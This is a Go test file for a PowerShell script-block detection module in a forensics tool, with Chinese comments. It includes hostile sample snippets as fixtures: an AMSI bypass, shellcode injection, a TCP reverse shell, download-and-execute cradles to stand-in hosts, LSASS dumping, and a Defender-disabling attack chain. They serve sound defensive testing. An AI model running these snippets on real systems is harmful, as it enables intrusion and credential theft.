package forensics

import (
	"strconv"
	"strings"
	"testing"

	"guardian/collector/shared"
	"guardian/model"
)

func TestPSScheduledTasksCDXMLModuleDefinitions(t *testing.T) {
	module := `
$script:ClassName = 'Root/Microsoft/Windows/TaskScheduler/MSFT_ScheduledTask'
$__cmdletization_objectModelWrapper = $script:MyModule
function Register-ScheduledTask {
    [CmdletBinding()] param($TaskName)
    $__cmdletization_objectModelWrapper.ProcessRecord($TaskName)
}
function New-ScheduledTask {
    [CmdletBinding()] param($Action)
    $__cmdletization_objectModelWrapper.ProcessRecord($Action)
}
Export-ModuleMember -Function 'Register-ScheduledTask', 'New-ScheduledTask'
`
	if score, reasons := psScriptBlockVerdict(module, false, true); score >= shared.RiskHighMin {
		t.Fatalf("module declarations scored %d: %v", score, reasons)
	}
	for _, script := range []string{
		"Register-ScheduledTask -TaskName Fixture -Action $action",
		module + "\nRegister-ScheduledTask -TaskName Fixture -Action $action",
		module + "\nRegister-WmiEvent -Class Fixture",
		module + "\nInvoke-Mimikatz",
	} {
		if score, reasons := psScriptBlockVerdict(script, false, true); score < shared.RiskHighMin {
			t.Errorf("action scored %d: %v", score, reasons)
		}
	}
}

// psBenignScripts 正常运维脚本。这组用例是本模块的地基而不是补充：
// 一个把日常脚本报成可疑的检测会被使用者整体关掉，那时它对真正的攻击也不再起作用。
// 新增任何判据后这组必须仍然全绿。
var psBenignScripts = []struct {
	name   string
	script string
}{{
	name: "带下载的部署脚本",
	// 单独一个 Invoke-WebRequest 是日常操作，不构成任何判据（对应 wlCmdSigs 里
	// 那条被标为 cmdOnly 的「远程下载/执行」）。
	script: `param([string]$Version = "1.2.3")
$ErrorActionPreference = 'Stop'
$url = "https://internal.repo.example.com/pkg/app-$Version.zip"
$dest = Join-Path $env:TEMP "app-$Version.zip"
Invoke-WebRequest -Uri $url -OutFile $dest -UseBasicParsing
Expand-Archive -Path $dest -DestinationPath 'C:\Program Files\App' -Force
Write-Host "installed $Version"`,
}, {
	name: "服务巡检脚本（含大量变量与字符串拼接）",
	script: `$services = @('W3SVC','MSSQLSERVER','Spooler','WinRM','Dnscache','Netlogon')
$report = @()
foreach ($s in $services) {
    $svc = Get-Service -Name $s -ErrorAction SilentlyContinue
    if ($null -eq $svc) { continue }
    $report += [pscustomobject]@{
        Name   = $svc.Name
        Status = $svc.Status.ToString()
        Start  = (Get-WmiObject Win32_Service -Filter "Name='$s'").StartMode
    }
}
$report | ConvertTo-Json -Depth 3 | Out-File -Encoding utf8 C:\ops\svc-report.json`,
}, {
	name: "证书与哈希处理（长十六进制串不该被当成 base64 载荷）",
	script: `$thumbprint = 'A1B2C3D4E5F60718293A4B5C6D7E8F90A1B2C3D4'
$cert = Get-ChildItem Cert:\LocalMachine\My | Where-Object { $_.Thumbprint -eq $thumbprint }
$hash = (Get-FileHash -Algorithm SHA256 -Path C:\ops\payload.zip).Hash
$expected = '9F86D081884C7D659A2FEAA0C55AD015A3BF4F1B2B0B822CD15D6C15B0F00A08'
if ($hash -ne $expected) { throw "hash mismatch: $hash" }
Write-Output "cert=$($cert.Subject) hash=$hash"`,
}, {
	name: "AD 报表（Get-ADUser 但不是 -Filter *）",
	script: `Import-Module ActiveDirectory
$cut = (Get-Date).AddDays(-90)
Get-ADUser -Filter 'Enabled -eq $true' -Properties LastLogonDate |
    Where-Object { $_.LastLogonDate -lt $cut } |
    Select-Object SamAccountName, LastLogonDate |
    Export-Csv -NoTypeInformation C:\ops\stale-users.csv`,
}, {
	name: "格式化输出（-f 但不是标识符打散）",
	script: `$rows = Get-ChildItem C:\logs -Filter *.log
foreach ($r in $rows) {
    Write-Host ("{0,-40} {1,10:N0} bytes  {2}" -f $r.Name, $r.Length, $r.LastWriteTime)
}
Write-Host ("total: {0} files" -f $rows.Count)`,
}, {
	name: "CDXML 自动生成的模块代码（加载 Get-NetTCPConnection 等命令时产生）",
	// 这段是实机抓到的真实 4104 形态，而且是本工具自己调用 Get-NetTCPConnection 时
	// Windows 加载 NetTCPIP 模块产生的。误报它意味着每次扫描都在给自己造证据：
	// 一台没有任何攻击的机器上稳定产出 18 条 high 级「可疑脚本」，全部指向我们自己。
	//
	// 它同时踩中三个曾经的判据：几十个 ${} 参数名、Warning 级别、Path 为空。
	// 保留完整形态是有意的——任何新增判据都必须先在这段代码上保持沉默。
	script: `#requires -version 3.0
try { Microsoft.PowerShell.Core\Set-StrictMode -Off } catch { }
$script:MyModule = $MyInvocation.MyCommand.ScriptBlock.Module
$script:MyModule.OnRemove = { }
function Get-NetTCPConnection
{
    [CmdletBinding(DefaultParameterSetName='cim:GetInstance0')]
    param(
        [Parameter(ParameterSetName='cim:GetInstance0', ValueFromPipelineByPropertyName=$true)]
        [ValidateNotNull()]
        [uint16[]] ${LocalPort},
        [Parameter(ParameterSetName='cim:GetInstance0', ValueFromPipelineByPropertyName=$true)]
        [ValidateNotNull()]
        [string[]] ${LocalAddress},
        [Parameter(ParameterSetName='cim:GetInstance0', ValueFromPipelineByPropertyName=$true)]
        [ValidateNotNull()]
        [uint16[]] ${RemotePort},
        [Parameter(ParameterSetName='cim:GetInstance0', ValueFromPipelineByPropertyName=$true)]
        [ValidateNotNull()]
        [string[]] ${RemoteAddress},
        [Parameter(ParameterSetName='cim:GetInstance0', ValueFromPipelineByPropertyName=$true)]
        [ValidateNotNull()]
        [uint32[]] ${OwningProcess},
        [Parameter(ParameterSetName='cim:GetInstance0')]
        [ValidateNotNull()]
        [uint16] ${RemotePortEnd},
        [Parameter(ParameterSetName='cim:GetInstance0')]
        [ValidateNotNull()]
        [uint16] ${LocalPortEnd},
        [Parameter()]
        [switch] ${AsJob},
        [Parameter()]
        [System.Management.Automation.PSCredential] ${Credential})
    begin {
        $__cmdletization_exceptionHandler = { param($obj) $PSCmdlet.WriteError($obj) }
        try {
            ${__cmdletization_queryBuilder} = $script:MyModule.GetQueryBuilder()
            if ($PSBoundParameters.ContainsKey('LocalPort')) {
                foreach ($i in ${LocalPort}) { ${__cmdletization_queryBuilder}.FilterByProperty('LocalPort', $i) }
            }
            if ($PSBoundParameters.ContainsKey('RemoteAddress')) {
                foreach ($i in ${RemoteAddress}) { ${__cmdletization_queryBuilder}.FilterByProperty('RemoteAddress', $i) }
            }
            ${__cmdletization_objectModelWrapper}.ProcessRecord(${__cmdletization_queryBuilder})
        } catch { throw }
    }
}
Microsoft.PowerShell.Core\Export-ModuleMember -Function 'Get-NetTCPConnection'`,
}}

// TestPSBenignScriptsNotFlagged 反向守护：正常运维脚本一条都不该上报。
func TestPSBenignScriptsNotFlagged(t *testing.T) {
	for _, tc := range psBenignScripts {
		t.Run(tc.name, func(t *testing.T) {
			// fromFile=true、warningLevel=false 是正常脚本的形态：由文件执行、
			// Windows 未判定可疑。
			score, reasons := psScriptBlockVerdict(tc.script, true, false)
			if score != 0 {
				t.Errorf("正常脚本被判为 %d 分，理由 %v——\n"+
					"误报会让使用者关掉整个维度，那时真正的恶意脚本也一起看不见了", score, reasons)
			}
			if cs, cr := psCmdSigHits(tc.script); cs != 0 {
				t.Errorf("命令行签名表在正常脚本上命中 %d 分：%v", cs, cr)
			}
		})
	}
}

// TestPSObfuscationIgnoresLongBenignScript 混淆判据必须用密度而非绝对数量：
// 否则一个足够长的正常脚本光靠体量就能凑够任何绝对阈值。
func TestPSObfuscationIgnoresLongBenignScript(t *testing.T) {
	// 一个 400 行左右的正常脚本，含少量反引号（PowerShell 里的续行转义是合法用法）。
	var sb strings.Builder
	sb.WriteString("$ErrorActionPreference = 'Stop'\n")
	for i := 0; i < 100; i++ {
		sb.WriteString("Copy-Item -Path C:\\src\\file" + shared.Itoa(i) + ".txt `\n    -Destination C:\\dst\\ -Force\n")
	}
	script := sb.String()
	// 100 个反引号，绝对数量远超 5 的阈值——靠密度判据挡住。
	if got := strings.Count(script, "`"); got < 50 {
		t.Fatalf("用例构造有误：反引号只有 %d 个，测不到密度判据", got)
	}
	score, hits, _ := psObfuscationScore(script)
	if score != 0 {
		t.Errorf("长正常脚本被判为混淆 %d 分：%v——判据应按密度而非绝对数量", score, hits)
	}
}

func TestPSObfuscationDetectsRealObfuscation(t *testing.T) {
	cases := []struct {
		name, script, wantHit string
	}{{
		name:    "反引号打断关键词",
		script:  "$a = 'x'; I`E`X (N`ew-Ob`ject Ne`t.We`bClie`nt).Down`loadStr`ing('http://x/a')",
		wantHit: "反引号",
	}, {
		name: "字符码拼装",
		script: "$c = [char]73 + [char]69 + [char]88; " +
			"$d = [char]105 + [char]101 + [char]120; & (Get-Command $c) $payload",
		wantHit: "字符码拼装",
	}, {
		name:    "格式化字符串逆序重排",
		script:  "$cmd = '{1}{0}' -f 'EX','I'; $obj = '{2}{0}{1}' -f 'ebCli','ent','Net.W'; & $cmd $obj",
		wantHit: "逆序重排",
	}, {
		name:    "字符串反转还原",
		script:  "$s = 'gnirtSdaolnwoD'; $r = $s.ToCharArray(); [array]::Reverse($r); & (-join $r)",
		wantHit: "反转",
	}}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			score, hits, feats := psObfuscationScore(tc.script)
			if score == 0 {
				t.Fatalf("未检出混淆")
			}
			if feats == 0 {
				t.Errorf("命中了 %d 分却报告 0 个特征，触发层会漏判", score)
			}
			if !strings.Contains(strings.Join(hits, " | "), tc.wantHit) {
				t.Errorf("理由 %v 未含 %q", hits, tc.wantHit)
			}
		})
	}
}

// TestPSFormatObfuscationNeedsReversedOrder 格式化重排的判据是占位符逆序，不是占位符数量。
//
// {0}{1} 是每个运维脚本都有的正常格式化输出，{1}{0} 才是混淆——攻击者必须打乱顺序
// 才能藏住原本的标识符。不看顺序的话这条判据会命中任何一行带两个占位符的日志格式化。
func TestPSFormatObfuscationNeedsReversedOrder(t *testing.T) {
	benign := []string{
		`Write-Host ("{0}{1}" -f $a, $b)`,
		`"{0} took {1}ms on {2}" -f $name, $ms, $host`,
		`$s = "{0}{1}{2}" -f 'a','b','c'`,
		`"{0}{0}" -f $x`, // 重复占位符是合法用法，不是逆序
	}
	for _, s := range benign {
		if psFormatObfuscation(s) {
			t.Errorf("正常格式化被判为混淆：%s", s)
		}
	}
	obfuscated := []string{
		`'{1}{0}' -f 'EX','I'`,
		`'{2}{0}{1}' -f 'ebCli','ent','Net.W'`,
	}
	for _, s := range obfuscated {
		if !psFormatObfuscation(s) {
			t.Errorf("逆序重排未被检出：%s", s)
		}
	}
}

// TestPSObfuscationTooShort 太短的片段没有统计意义。4104 里存在大量单行记录
// （交互式输入的每一行都会记一条），按统计特征判它们只会制造噪声。
func TestPSObfuscationTooShort(t *testing.T) {
	for _, s := range []string{"", "ls", "`a`b`c`d`e", "[char]1[char]2[char]3[char]4"} {
		if score, _, _ := psObfuscationScore(s); score != 0 {
			t.Errorf("%q 判为 %d 分，短片段应返回 0", s, score)
		}
	}
}

// TestPSContextSignalsNeverTriggerAlone 上下文信号只能加权，永远不能独立触发上报。
//
// 这条测试守的是本模块最贵的一次教训。Warning 级别 + Path 为空曾被当作可以累加进
// 总分的独立证据，实机结果是：本工具自己调用 Get-NetTCPConnection 时，Windows 加载
// CDXML 模块产生的 4104 记录全部是 Warning 级、Path 全部为空，于是在一台完全干净的
// 机器上产出 18 条 high 级误报——我们自己的扫描动作成了自己报告里的「攻击证据」。
//
// 一个在所有正常记录上都为真的信号，不携带任何区分恶意的信息。
func TestPSContextSignalsNeverTriggerAlone(t *testing.T) {
	for _, tc := range psBenignScripts {
		t.Run(tc.name, func(t *testing.T) {
			// 最不利的组合：Windows 判为 Warning 且不来自文件——这恰好是
			// 每一次正常的模块加载在 4104 里的真实形态。
			score, reasons := psScriptBlockVerdict(tc.script, false, true)
			if score != 0 {
				t.Errorf("干净脚本仅凭上下文信号就被判为 %d 分，理由 %v\n"+
					"Warning 级别与 Path 为空在正常系统上是常态，不能参与触发判断", score, reasons)
			}
		})
	}
}

// TestPSSingleObfFeatureNeverTriggersAlone 没有实质性签名时，单个混淆特征不足以上报。
//
// 每条混淆判据在正常代码里都有反例：续行反引号、正常的 -f 格式化、长指纹串。
// 单独成立时它们的假阳性率高到不可用，而多个特征同时出现在正常脚本里几乎不可能。
func TestPSSingleObfFeatureNeverTriggersAlone(t *testing.T) {
	// 各构造一段只踩中一个混淆特征、且不含任何恶意签名的代码。
	singles := []struct{ name, script string }{
		{"仅长 base64（形似证书串的配置值）",
			"$blob = '" + strings.Repeat("QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVph", 4) + "'\n" +
				"Set-Content -Path C:\\ops\\license.dat -Value $blob -Encoding ascii\n" +
				"Write-Host 'license written'"},
		{"仅 -join 密集（拼接报表字段）",
			"$rows = Get-Process | Select-Object Name,Id\n" +
				strings.Repeat("$line = ($rows.Name -join ',') + ($rows.Id -join ';')\n", 4)},
	}
	for _, tc := range singles {
		t.Run(tc.name, func(t *testing.T) {
			_, _, feats := psObfuscationScore(tc.script)
			if feats != 1 {
				t.Fatalf("用例构造有误：命中 %d 个特征，本测试要的是恰好 1 个", feats)
			}
			if score, reasons := psScriptBlockVerdict(tc.script, true, false); score != 0 {
				t.Errorf("单个混淆特征就触发了上报（%d 分）：%v", score, reasons)
			}
		})
	}
}

// TestPSObfuscationOnlyStaysBelowHigh 确认被混淆但没识别出意图时，结论压在 high 以下。
//
// high 是给「知道它要干什么」的结论留的位置。只能确认「这段代码被刻意打散了」时，
// 判断还得靠人——占满 high 会挤掉真正指名道姓的发现。
func TestPSObfuscationOnlyStaysBelowHigh(t *testing.T) {
	// 三个混淆特征齐活，但不含任何 psScriptSigs 里的实质性签名。
	script := "$q = 'A'; " + strings.Repeat("$q += [char]65 + [char]66 + [char]67 + [char]68; ", 3) +
		"$w = '{1}{0}' -f 'BB','AA'; $e = `A`B`C`D`E`F; $r = $w + $e"
	score, reasons := psScriptBlockVerdict(script, false, true)
	if score == 0 {
		t.Fatalf("多特征混淆未被检出")
	}
	if score >= shared.RiskHighMin {
		t.Errorf("纯混淆（无签名命中）判为 %d 分达到 high，应压在 %d 以下：%v",
			score, shared.RiskHighMin, reasons)
	}
}

func TestPSScriptBlockVerdictMaliciousSamples(t *testing.T) {
	cases := []struct {
		name, script string
		wantMin      int
		wantHit      string
	}{{
		name: "内存加载程序集（无文件执行）",
		script: `$bytes = [Convert]::FromBase64String($enc)
$asm = [System.Reflection.Assembly]::Load($bytes)
$asm.EntryPoint.Invoke($null, @())`,
		wantMin: 60, wantHit: "内存加载",
	}, {
		name: "shellcode 注入",
		script: `$sc = [Byte[]]@(0xfc,0x48,0x83,0xe4,0xf0)
$addr = [Kernel32]::VirtualAlloc(0, $sc.Length, 0x3000, 0x40)
[System.Runtime.InteropServices.Marshal]::Copy($sc, 0, $addr, $sc.Length)
[Kernel32]::CreateRemoteThread($h, 0, 0, $addr, 0, 0, 0)`,
		wantMin: 70, wantHit: "shellcode",
	}, {
		name: "AMSI 绕过",
		script: `$a = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$f = $a.GetField('amsiInitFailed','NonPublic,Static')
$f.SetValue($null, $true)`,
		wantMin: 60, wantHit: "AMSI",
	}, {
		name: "ETW 致盲",
		script: `$ntdll = [Win32]::GetModuleHandle("ntdll.dll")
$etw = [Win32]::GetProcAddress($ntdll, "EtwEventWrite")
[Win32]::VirtualProtect($etw, 1, 0x40, [ref]$old)`,
		wantMin: 60, wantHit: "ETW",
	}, {
		name: "DPAPI 凭据解密",
		script: `Add-Type -AssemblyName System.Security
$blob = [IO.File]::ReadAllBytes("$env:APPDATA\creds.dat")
$plain = [System.Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'CurrentUser')`,
		wantMin: 60, wantHit: "DPAPI",
	}, {
		name: "WMI 订阅持久化",
		script: `$filter = Set-WmiInstance -Class __EventFilter -Namespace root\subscription -Arguments @{Name='upd';Query=$q}
$consumer = Set-WmiInstance -Class CommandLineEventConsumer -Namespace root\subscription -Arguments @{Name='upd';CommandLineTemplate=$cmd}`,
		wantMin: 50, wantHit: "持久化",
	}, {
		name: "TCP 反弹 shell",
		script: `$client = New-Object System.Net.Sockets.TCPClient('10.0.0.5',4444)
$stream = $client.GetStream()
while($true){ $r = $stream.Read($b,0,$b.Length); $out = (iex $cmd 2>&1); $stream.Write($sb,0,$sb.Length) }`,
		wantMin: 60, wantHit: "TCP",
	}, {
		name: "下载后直接执行（不落盘）",
		script: `$u = 'http://198.51.100.7/a.ps1'
IEX (New-Object Net.WebClient).DownloadString($u)
Write-Host 'done'`,
		wantMin: 70, wantHit: "载荷不落盘",
	}, {
		name: "PowerView 域侦察",
		script: `Import-Module .\PowerView.ps1
Get-NetDomain
Get-NetUser -SPN | Select-Object samaccountname, serviceprincipalname
Invoke-ShareFinder -CheckShareAccess`,
		wantMin: 50, wantHit: "域内侦察",
	}}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			score, reasons := psScriptBlockVerdict(tc.script, true, false)
			if score < tc.wantMin {
				t.Errorf("分数 = %d, 至少要 %d；理由 %v", score, tc.wantMin, reasons)
			}
			if !strings.Contains(strings.Join(reasons, " | "), tc.wantHit) {
				t.Errorf("理由 %v 未含 %q", reasons, tc.wantHit)
			}
		})
	}
}

// TestPSScriptBlockVerdictContextBonus 无文件执行与 Windows 自判可疑这两个信号
// 必须体现在结论里：前者说明磁盘上没有任何可比对的东西，后者说明系统自己都觉得不对。
func TestPSScriptBlockVerdictContextBonus(t *testing.T) {
	script := `$asm = [System.Reflection.Assembly]::Load($bytes); $asm.EntryPoint.Invoke($null,@())`

	base, _ := psScriptBlockVerdict(script, true, false)
	noFile, nfReasons := psScriptBlockVerdict(script, false, false)
	warn, wReasons := psScriptBlockVerdict(script, true, true)

	if noFile <= base {
		t.Errorf("无文件执行未加分（%d vs %d）", noFile, base)
	}
	if !strings.Contains(strings.Join(nfReasons, " "), "磁盘上无对应文件") {
		t.Errorf("必须说明磁盘上无可扫描文件，实际理由：%v", nfReasons)
	}
	if warn <= base {
		t.Errorf("Warning 级别未加分（%d vs %d）", warn, base)
	}
	if !strings.Contains(strings.Join(wReasons, " "), "Warning") {
		t.Errorf("必须说明该记录是 Windows 自身判定可疑写下的，实际理由：%v", wReasons)
	}

	// 干净脚本不能因为这两个上下文信号就被报出来：它们是加权项，不是独立判据。
	// 交互式 PowerShell 的每一行都是「无文件执行」，按此上报等于把控制台历史全报一遍。
	if s, _ := psScriptBlockVerdict("Get-Process | Sort-Object CPU -Descending | Select -First 10", false, true); s != 0 {
		t.Errorf("干净脚本仅因无文件+Warning 就被判 %d 分——"+
			"交互式输入的每一行都是这个形态，会把控制台历史全部报成可疑", s)
	}
}

// TestPSCmdSigHitsReportsFullChain 4104 判的是整段脚本，攻击链上的每一步都要报。
// 只报第一个命中（4688 那边的做法）会把「关防护→下载→抓凭据」压成一条。
func TestPSCmdSigHitsReportsFullChain(t *testing.T) {
	chain := `Set-MpPreference -DisableRealtimeMonitoring $true
Add-MpPreference -ExclusionPath C:\Windows\Temp
$dump = "C:\Windows\Temp\l.dmp"
rundll32 C:\windows\system32\comsvcs.dll, MiniDump 640 $dump full
net user svc_backup 'P@ss' /add
net localgroup Administrators svc_backup /add
vssadmin delete shadows /all /quiet`
	score, reasons := psCmdSigHits(chain)
	if len(reasons) < 4 {
		t.Errorf("只报了 %d 条：%v——整段脚本里的每个攻击步骤都该单独列出", len(reasons), reasons)
	}
	if score < 200 {
		t.Errorf("累计分 = %d，多步攻击链应显著高于单步", score)
	}
	// cmdOnly 的两条不该出现在脚本判定里。
	joined := strings.Join(reasons, " | ")
	for _, notWant := range []string{"远程下载/执行", "AMSI 绕过"} {
		if strings.Contains(joined, notWant) {
			t.Errorf("cmdOnly 签名 %q 泄漏进了脚本判定：%s", notWant, joined)
		}
	}
}

// TestPSMergeFragmentsRebuildsScript 分片不合并的后果不是漏细节，而是判定对象整个错位：
// 恶意逻辑常在脚本中后段，只看第 1 片会得出「这脚本没问题」的结论。
func TestPSMergeFragmentsRebuildsScript(t *testing.T) {
	frags := []psScriptBlock{
		// 采集侧按时间倒序给进来，分片顺序也可能是乱的——合并要按 MessageNumber 排。
		{BlockID: "blk-1", MsgNum: 2, MsgTotal: 2, Time: "2026-08-20 10:00:01",
			Script: "$addr = [Kernel32]::VirtualAlloc(0,$sc.Length,0x3000,0x40)\n[Kernel32]::CreateRemoteThread($h,0,0,$addr,0,0,0)"},
		{BlockID: "blk-1", MsgNum: 1, MsgTotal: 2, Time: "2026-08-20 10:00:00",
			Script: "function Write-Log($m){ Add-Content C:\\ops\\log.txt $m }\nWrite-Log 'start'\n"},
	}
	got := psMergeFragments(frags)
	if len(got) != 1 {
		t.Fatalf("合并后 = %d 条, want 1", len(got))
	}
	if !strings.HasPrefix(got[0].Script, "function Write-Log") {
		t.Errorf("未按 MessageNumber 排序，正文开头是 %q", psScriptSummary(got[0].Script, 40))
	}
	// 第 1 片是无害的日志函数，只判它会漏掉整个注入逻辑。
	if score, _ := psScriptBlockVerdict(frags[1].Script, true, false); score != 0 {
		t.Fatalf("用例构造有误：第 1 片本身应无判据，实得 %d", score)
	}
	if score, _ := psScriptBlockVerdict(got[0].Script, true, false); score == 0 {
		t.Error("合并后仍未检出注入——分片合并没起作用")
	}
	// 时间取最早的那片，即脚本开始记录的时刻。
	if got[0].Time != "2026-08-20 10:00:00" {
		t.Errorf("时间 = %q, want 最早的分片时间", got[0].Time)
	}
}

// TestPSMergeFragmentsDedupsRepeatedExecution 同一段脚本被跑 N 次时 ScriptBlockId 相同，
// 按 ID 分组顺带完成去重——否则一个每分钟执行的计划任务脚本能刷满整页报告。
func TestPSMergeFragmentsDedupsRepeatedExecution(t *testing.T) {
	var in []psScriptBlock
	for i := 0; i < 50; i++ {
		in = append(in, psScriptBlock{BlockID: "same-block", MsgNum: 1, MsgTotal: 1,
			Script: "IEX (New-Object Net.WebClient).DownloadString('http://x/a')"})
	}
	if got := psMergeFragments(in); len(got) != 1 {
		t.Errorf("重复执行的同一脚本合并后 = %d 条, want 1", len(got))
	}

	// 没有 ScriptBlockId 时退回按内容去重，不能变成「每条都是独立一组」。
	var noID []psScriptBlock
	for i := 0; i < 10; i++ {
		noID = append(noID, psScriptBlock{Script: "Get-Process"})
	}
	if got := psMergeFragments(noID); len(got) != 1 {
		t.Errorf("无 BlockID 时按内容去重失败 = %d 条, want 1", len(got))
	}
}

// TestPSMergeFragmentsPreservesOrder 采集侧按时间倒序给进来，最近的事件应排在报告前面。
func TestPSMergeFragmentsPreservesOrder(t *testing.T) {
	in := []psScriptBlock{
		{BlockID: "c", Script: "3"},
		{BlockID: "a", Script: "1"},
		{BlockID: "b", Script: "2"},
	}
	got := psMergeFragments(in)
	if len(got) != 3 {
		t.Fatalf("= %d 条, want 3", len(got))
	}
	for i, want := range []string{"c", "a", "b"} {
		if got[i].BlockID != want {
			t.Errorf("第 %d 条 = %q, want %q（顺序被打乱）", i, got[i].BlockID, want)
		}
	}
}

func TestPSScriptBlockItems(t *testing.T) {
	malicious := `$asm = [System.Reflection.Assembly]::Load($bytes)
$asm.EntryPoint.Invoke($null, @())`

	t.Run("干净脚本不产出条目", func(t *testing.T) {
		in := []psScriptBlock{{BlockID: "x", Script: psBenignScripts[0].script, Path: `C:\ops\deploy.ps1`}}
		if got := psScriptBlockItems(in); len(got) != 0 {
			t.Errorf("= %d 条, want 0：%+v", len(got), got)
		}
	})

	t.Run("空正文跳过", func(t *testing.T) {
		in := []psScriptBlock{{BlockID: "x", Script: "   \n\t "}}
		if got := psScriptBlockItems(in); len(got) != 0 {
			t.Errorf("= %d 条, want 0", len(got))
		}
	})

	t.Run("恶意脚本产出条目且字段完整", func(t *testing.T) {
		in := []psScriptBlock{{
			Time: "2026-08-20 03:14:00", BlockID: "blk", Script: malicious,
			Path: `C:\Users\Public\upd.ps1`, MsgNum: 1, MsgTotal: 1,
		}}
		got := psScriptBlockItems(in)
		if len(got) != 1 {
			t.Fatalf("= %d 条, want 1", len(got))
		}
		it := got[0]
		if it.EventID != psEventScriptBlock {
			t.Errorf("EventID = %d, want %d", it.EventID, psEventScriptBlock)
		}
		if it.Time != "2026-08-20 03:14:00" {
			t.Errorf("Time = %q", it.Time)
		}
		if it.Channel != psChannelLabel {
			t.Errorf("Channel = %q, want %q", it.Channel, psChannelLabel)
		}
		if !strings.Contains(it.Detail, `C:\Users\Public\upd.ps1`) {
			t.Errorf("Detail 应含脚本路径，实际 %q", it.Detail)
		}
		if it.RiskScore == 0 || len(it.RiskReasons) == 0 {
			t.Errorf("评分/理由为空：%+v", it)
		}
	})

	t.Run("无文件执行在 Detail 里说明", func(t *testing.T) {
		in := []psScriptBlock{{BlockID: "blk", Script: malicious}} // Path 为空
		got := psScriptBlockItems(in)
		if len(got) != 1 {
			t.Fatalf("= %d 条, want 1", len(got))
		}
		if !strings.Contains(got[0].Detail, "内存执行") {
			t.Errorf("Detail 应标明无脚本文件，实际 %q", got[0].Detail)
		}
	})

	// 正文被截断时必须说清，否则「已检查」的印象会盖过「只检查了前 N 字符」的事实。
	t.Run("正文被截断必须如实声明", func(t *testing.T) {
		in := []psScriptBlock{{BlockID: "blk", Script: malicious, TrueLen: 87000}}
		got := psScriptBlockItems(in)
		if len(got) != 1 {
			t.Fatalf("= %d 条, want 1", len(got))
		}
		joined := strings.Join(got[0].RiskReasons, " | ")
		if !strings.Contains(joined, "87000") || !strings.Contains(joined, "仅判定了前") {
			t.Errorf("未声明正文被截断：%s", joined)
		}
		if !strings.Contains(joined, psOperationalChannel) {
			t.Errorf("未给出查全文的位置：%s", joined)
		}
	})

	t.Run("分片记录在理由里说明已合并", func(t *testing.T) {
		in := []psScriptBlock{{BlockID: "blk", Script: malicious, MsgNum: 1, MsgTotal: 3}}
		got := psScriptBlockItems(in)
		if len(got) != 1 {
			t.Fatalf("= %d 条, want 1", len(got))
		}
		if !strings.Contains(strings.Join(got[0].RiskReasons, " "), "分片") {
			t.Errorf("未说明分片合并：%v", got[0].RiskReasons)
		}
	})

	t.Run("条目数有上限", func(t *testing.T) {
		var in []psScriptBlock
		for i := 0; i < psMaxItems*3; i++ {
			in = append(in, psScriptBlock{BlockID: "blk-" + shared.Itoa(i), Script: malicious})
		}
		if got := psScriptBlockItems(in); len(got) != psMaxItems {
			t.Errorf("= %d 条, want %d", len(got), psMaxItems)
		}
	})
}

func TestPSScriptBlockCoverageLimits(t *testing.T) {
	tracker := model.NewSourceTracker()
	blocks := []psScriptBlock{
		{BlockID: "wide", MsgNum: 1, Script: strings.Repeat(" ", psScriptMergedLimit)},
		{BlockID: "wide", MsgNum: 2, Script: "Write-Output ok"},
	}
	for i := range psMaxItems + 1 {
		blocks = append(blocks, psScriptBlock{BlockID: strconv.Itoa(i), Script: "$asm = [System.Reflection.Assembly]::Load($bytes)"})
	}
	shared.WithSourceTracker(tracker, func() {
		if got := len(psScriptBlockItems(blocks)); got != psMaxItems {
			t.Fatalf("kept %d script findings, want %d", got, psMaxItems)
		}
	})
	got := tracker.List()
	if len(got) != 2 || got[0].Status != model.SourceHitLimit || got[1].Status != model.SourceHitLimit {
		t.Fatalf("want incomplete coverage for merged script and result limits, got %+v", got)
	}
}

// TestPSScriptSummaryNeverLeaksSecrets 与 cred_parse.go 同一条红线：这份报告会被导出成
// HTML、装进证据包、发给甲方。摘要按匹配位置截取会正好把 $pass='...' 带出来，
// 所以只取开头。任何让本测试失败的改动都不该合并，哪怕它让报告更「详细」。
func TestPSScriptSummaryNeverLeaksSecrets(t *testing.T) {
	fakeGH := "ghp_" + "wWPw5k4aXcaT4fNP0UcnZwJUVFk6LO0pINUx"
	script := `function Connect-Db {
    param($Server)
    # 下面是攻击者留在脚本里的凭据，绝不能进报告
    $password = 'Sup3rS3cr3t!Pa55'
    $apiKey = 'AKIAIOSFODNN7EXAMPLE'
    $token = '` + fakeGH + `'
    $conn = "Server=$Server;Password=$password"
    [System.Reflection.Assembly]::Load($bytes)
}`
	// 用报告实际使用的宽度（psScriptBlockItems 里传的是 200）。
	summary := psScriptSummary(script, 200)
	for _, secret := range []string{"Sup3rS3cr3t!Pa55", "AKIAIOSFODNN7EXAMPLE", fakeGH} {
		if strings.Contains(summary, secret) {
			t.Errorf("摘要泄露了凭据 %q：\n%s\n"+
				"摘要只应取脚本开头，不得按命中位置截取上下文", secret, summary)
		}
	}
	// 端到端也要守住：报告里的 Detail 与 RiskReasons 都不能带出正文里的口令。
	items := psScriptBlockItems([]psScriptBlock{{BlockID: "blk", Script: script, Path: `C:\t.ps1`}})
	if len(items) != 1 {
		t.Fatalf("用例构造有误：应产出 1 条，实得 %d", len(items))
	}
	all := items[0].Detail + " " + strings.Join(items[0].RiskReasons, " ")
	if strings.Contains(all, "Sup3rS3cr3t") || strings.Contains(all, "AKIAIOSFODNN7EXAMPLE") {
		t.Errorf("上报条目里带出了凭据：%s", all)
	}
}

// TestPSRedactKeepsIdentifiers 遮蔽掉的必须只是值。变量名、函数名、命令名是报告里
// 辨识这段脚本的全部依据，连它们一起遮掉等于把条目变成一行「某个脚本可疑」。
func TestPSRedactKeepsIdentifiers(t *testing.T) {
	script := `function Connect-Db {
    $password = 'Sup3rS3cr3t!Pa55'
    Invoke-Sqlcmd -ServerInstance $Server -Query $q
}`
	got := psScriptSummary(script, 300)
	for _, want := range []string{"Connect-Db", "$password", "Invoke-Sqlcmd", "-ServerInstance"} {
		if !strings.Contains(got, want) {
			t.Errorf("摘要丢失了辨识信息 %q：%s", want, got)
		}
	}
	if !strings.Contains(got, "已遮蔽") {
		t.Errorf("未标注遮蔽痕迹，读者会以为脚本原文就是这样：%s", got)
	}
}

// TestPSRedactDoesNotAffectVerdict 遮蔽只能作用在展示路径上。
// 一旦它被挪到判定前面，签名就匹配不到被遮掉的那段，检测会静默失效——
